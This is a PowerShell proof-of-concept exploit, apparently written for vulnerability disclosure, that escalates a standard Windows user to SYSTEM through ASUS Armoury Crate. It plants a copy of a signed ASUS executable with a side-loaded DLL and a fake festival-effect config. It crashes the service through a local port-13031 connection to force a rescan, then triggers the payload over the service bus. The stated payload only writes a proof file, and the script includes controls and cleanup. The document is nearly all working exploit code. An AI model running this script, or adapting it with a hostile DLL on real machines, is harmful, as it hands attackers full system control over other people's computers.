<#
  ASUS Armoury Crate (app 6.7.6.0 / ArmouryCrate.Service.exe 6.7.4.0) - standard user -> NT AUTHORITY\SYSTEM
  FestsEffect "SetFestivalsEffect" bus route, triggered on demand through the 6.7.x 13031 trust-gate crash.

  Run as a STANDARD (non-admin) user:
      powershell -ExecutionPolicy Bypass -File .\FestsEffectLPE.ps1 [-Control] [-Egg <name>] [-NoCrash]
      powershell -ExecutionPolicy Bypass -File .\FestsEffectLPE.ps1 -Cleanup

  Payload is BENIGN: bin\payload_CommonPlugin.dll writes its own token SID / integrity level to
  C:\Windows\System32\asus_ac_festseffect_poc_SYSTEM.txt (proof) and C:\ProgramData\ASUS\asus_ac_festseffect_poc.txt.
  Do not use against systems you do not own.
#>
param(
  [string]$Egg = ("PoCEgg" + (Get-Random -Minimum 10000 -Maximum 99999)),
  [switch]$Control,     # first send a request for an egg that does not exist (negative control: must NOT launch)
  [switch]$NoCrash,     # never crash/restart the service; only plant + request (use after a reboot)
  [switch]$Cleanup      # remove everything this user planted (the System32 proof file needs an admin)
)
$ErrorActionPreference = 'Stop'
$Here   = $PSScriptRoot
$Data   = 'C:\ProgramData\ASUS\FestsEffect\data'
$Fep    = Join-Path $Data 'FestivalExecutionProvider'
$Work   = Join-Path $env:LOCALAPPDATA 'ACFestPoC'
$BusDir = Join-Path $Work 'bus'
$CrashD = Join-Path $Work 'gate'
$SignedExe = 'C:\Program Files\ASUS\ROG Live Service\ROGLiveService.exe'
$Proof  = 'C:\Windows\System32\asus_ac_festseffect_poc_SYSTEM.txt'
$Proof2 = 'C:\ProgramData\ASUS\asus_ac_festseffect_poc.txt'

function Say([string]$m, [string]$c = 'Gray') { Write-Host ("[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss'), $m) -ForegroundColor $c }
function ProofStamp { if (Test-Path $Proof) { (Get-Item $Proof).LastWriteTimeUtc.Ticks } else { 0 } }
function SvcPid { (Get-Process -Name 'ArmouryCrate.Service' -ErrorAction SilentlyContinue | Select-Object -First 1).Id }

if ($Cleanup) {
  foreach ($p in @($Fep, $BusDir, $CrashD, $Work)) { if (Test-Path $p) { Remove-Item $p -Recurse -Force -ErrorAction SilentlyContinue; Say "removed $p" } }
  Get-ChildItem $Data -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -like 'PoCEgg*' -or (Get-Acl $_.FullName).Owner -eq "$env:USERDOMAIN\$env:USERNAME" } |
    ForEach-Object { Remove-Item $_.FullName -Recurse -Force -ErrorAction SilentlyContinue; Say ("removed " + $_.FullName) }
  Remove-Item $Proof2 -Force -ErrorAction SilentlyContinue
  if (Test-Path $Proof) { Say "$Proof remains: only an administrator can delete it (that is the point of the proof)." 'Yellow' }
  exit 0
}

# ---------------------------------------------------------------- 0. preflight
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
$isAdmin = ([Security.Principal.WindowsPrincipal]$id).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$il = ((whoami /groups) | Select-String 'Mandatory Label\\(\S+) Mandatory Level').Matches.Groups[1].Value
Say ("user={0}  admin={1}  integrity={2}" -f $id.Name, $isAdmin, $il) 'Cyan'
if ($isAdmin) { Say 'You are an administrator: the PoC is meant to be run by a STANDARD user.' 'Yellow' }
try { Set-Content 'C:\Windows\System32\asus_ac_festseffect_poc_control.txt' 'x' -ErrorAction Stop; Say 'control: this account CAN write System32 (not a standard user) - result would prove nothing.' 'Yellow' }
catch { Say 'control: this account cannot write to C:\Windows\System32 (expected for a standard user)' }
$svcExe = 'C:\Program Files\ASUS\Armoury Crate Service\ArmouryCrate.Service.exe'
if (-not (Test-Path $svcExe)) { Say 'Armoury Crate Service not installed.' 'Red'; exit 3 }
if (-not (Test-Path $SignedExe)) { Say "$SignedExe not found (ROG Live Service is installed with Armoury Crate)." 'Red'; exit 3 }
$sig = Get-AuthenticodeSignature $SignedExe
Say ("ArmouryCrate.Service.exe {0}; ROGLiveService.exe {1} signature={2} ({3})" -f (Get-Item $svcExe).VersionInfo.FileVersion, (Get-Item $SignedExe).VersionInfo.FileVersion, $sig.Status, ($sig.SignerCertificate.Subject -split ',')[0])
Say ("service pid={0}; proof file present before run: {1}" -f (SvcPid), (Test-Path $Proof))
foreach ($f in 'payload_CommonPlugin.dll', 'bus_CommonPlugin.dll') { if (-not (Test-Path (Join-Path $Here "bin\$f"))) { Say "missing bin\$f" 'Red'; exit 3 } }

# ---------------------------------------------------------------- 1. plant (user-owned tree under ProgramData\ASUS)
New-Item -ItemType Directory -Force -Path $Fep | Out-Null
Copy-Item $SignedExe (Join-Path $Fep 'CustomShape.exe') -Force
Copy-Item (Join-Path $Here 'bin\payload_CommonPlugin.dll') (Join-Path $Fep 'CommonPlugin.dll') -Force
$eggDir = Join-Path $Data $Egg
New-Item -ItemType Directory -Force -Path $eggDir | Out-Null
$ini = "[GENERAL]`r`nStartTime=2026-01-01 00-00-00`r`nEndTime=2099-12-31 23-59-59`r`nTask_StartTime=2026-01-01 00-00-00`r`nRepeatable=TRUE`r`nPriority=99`r`n"
[IO.File]::WriteAllText((Join-Path $eggDir 'config.ini'), $ini, [Text.Encoding]::ASCII)
Say ("planted: {0}\CustomShape.exe (copy of the ASUS-signed ROGLiveService.exe) + CommonPlugin.dll (payload); egg '{1}'; owner={2}" -f $Fep, $Egg, (Get-Acl $Fep).Owner) 'Green'

# ---------------------------------------------------------------- bus request helper
New-Item -ItemType Directory -Force -Path $BusDir | Out-Null
Copy-Item $SignedExe (Join-Path $BusDir 'acbus.exe') -Force
Copy-Item (Join-Path $Here 'bin\bus_CommonPlugin.dll') (Join-Path $BusDir 'CommonPlugin.dll') -Force
function Invoke-Bus([string]$name) {
  Get-Process acbus -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
  [IO.File]::WriteAllText((Join-Path $BusDir 'cfg.txt'), "$name`n1`n254", [Text.Encoding]::ASCII)
  Remove-Item (Join-Path $BusDir 'bus.log') -Force -ErrorAction SilentlyContinue
  $before = ProofStamp
  $p = Start-Process (Join-Path $BusDir 'acbus.exe') -PassThru -WindowStyle Hidden
  Say ("bus: SetFestivalsEffect('{0}') from {1}\acbus.exe (pid {2}, a copy of an ASUS-signed EXE)" -f $name, $BusDir, $p.Id)
  $t = Get-Date
  while (((Get-Date) - $t).TotalSeconds -lt 50) {
    Start-Sleep 2
    if ((ProofStamp) -ne $before) { break }
    if ($p.HasExited -and ((Get-Date) - $t).TotalSeconds -gt 30) { break }
  }
  Get-Process acbus -ErrorAction SilentlyContinue | Stop-Process -Force -ErrorAction SilentlyContinue
  $log = Get-Content (Join-Path $BusDir 'bus.log') -ErrorAction SilentlyContinue
  $hs = [bool]($log | Select-String 'HANDSHAKE ACCEPTED')
  Copy-Item (Join-Path $BusDir 'bus.log') (Join-Path $Work ("bus-{0}-{1}.log" -f $name, (Get-Date -Format 'HHmmss'))) -Force -ErrorAction SilentlyContinue
  $fired = (ProofStamp) -ne $before
  Say ("      handshake accepted={0}; payload ran={1}" -f $hs, $fired) $(if ($fired) { 'Green' } else { 'Gray' })
  if (-not $hs) { Say ("      bus.log tail: " + (($log | Select-Object -Last 4) -join ' | ')) 'Yellow' }
  return $fired
}

# ---------------------------------------------------------------- 2. optional negative control
if ($Control) {
  Say '--- negative control: request for an egg that does not exist (must NOT launch)' 'Cyan'
  if (Invoke-Bus ('NoSuchEgg' + (Get-Random -Maximum 99999))) { Say 'CONTROL FAILED: payload ran for a non-existent egg' 'Red'; exit 4 }
}

# ---------------------------------------------------------------- 3. request; if the egg is not registered yet, force a rescan
Say "--- request for egg '$Egg'" 'Cyan'
$ok = Invoke-Bus $Egg
if (-not $ok) {
  if ($NoCrash) { Say 'egg not registered yet and -NoCrash given: reboot (the service rescans eggs at start), then run again with -NoCrash.' 'Yellow'; exit 2 }
  Say '--- egg not registered yet: restart the service via the 6.7.x 13031 trust-gate crash' 'Cyan'
  New-Item -ItemType Directory -Force -Path $CrashD | Out-Null
  & icacls.exe $CrashD /inheritance:r /grant:r "${env:USERNAME}:(OI)(CI)F" | Out-Null      # SYSTEM can no longer read the client image
  Copy-Item "$env:WINDIR\System32\curl.exe" (Join-Path $CrashD 'c.exe') -Force
  $old = SvcPid
  Say ("connecting to 127.0.0.1:13031 from {0}\c.exe (unreadable to SYSTEM); service pid={1}" -f $CrashD, $old)
  & cmd.exe /c ('"' + (Join-Path $CrashD 'c.exe') + '" -s -m 10 telnet://127.0.0.1:13031 < nul') | Out-Null
  $t = Get-Date; $new = $null
  do { Start-Sleep 2; $new = SvcPid } while ((-not $new -or $new -eq $old) -and ((Get-Date) - $t).TotalSeconds -lt 90)
  if (-not $new -or $new -eq $old) {
    Say ("service did not come back with a new pid (now: '{0}'). SCM restarts it only twice per 24 h." -f $new) 'Yellow'
    Say 'Reboot (any user can), then run again with:  -NoCrash -Egg ' + $Egg 'Yellow'; exit 2
  }
  Say ("service restarted: pid {0} -> {1} after {2}s; waiting 30 s for the plugins to load and rescan" -f $old, $new, [int]((Get-Date) - $t).TotalSeconds)
  Start-Sleep 30
  Say "--- request for egg '$Egg' after the restart" 'Cyan'
  $ok = Invoke-Bus $Egg
}

# ---------------------------------------------------------------- 4. result
if ($ok) {
  Say '=== SUCCESS: the ArmouryCrate service (LocalSystem) launched the user-planted EXE + DLL ===' 'Green'
  Get-Content $Proof | Select-Object -Last 7 | ForEach-Object { Write-Host "    $_" -ForegroundColor Green }
  Say "proof: $Proof (a standard user cannot write there)  |  cleanup: -Cleanup" 'Green'
  exit 0
}
Say 'FAILED: payload did not run. See bus logs in ' + $Work 'Red'; exit 1
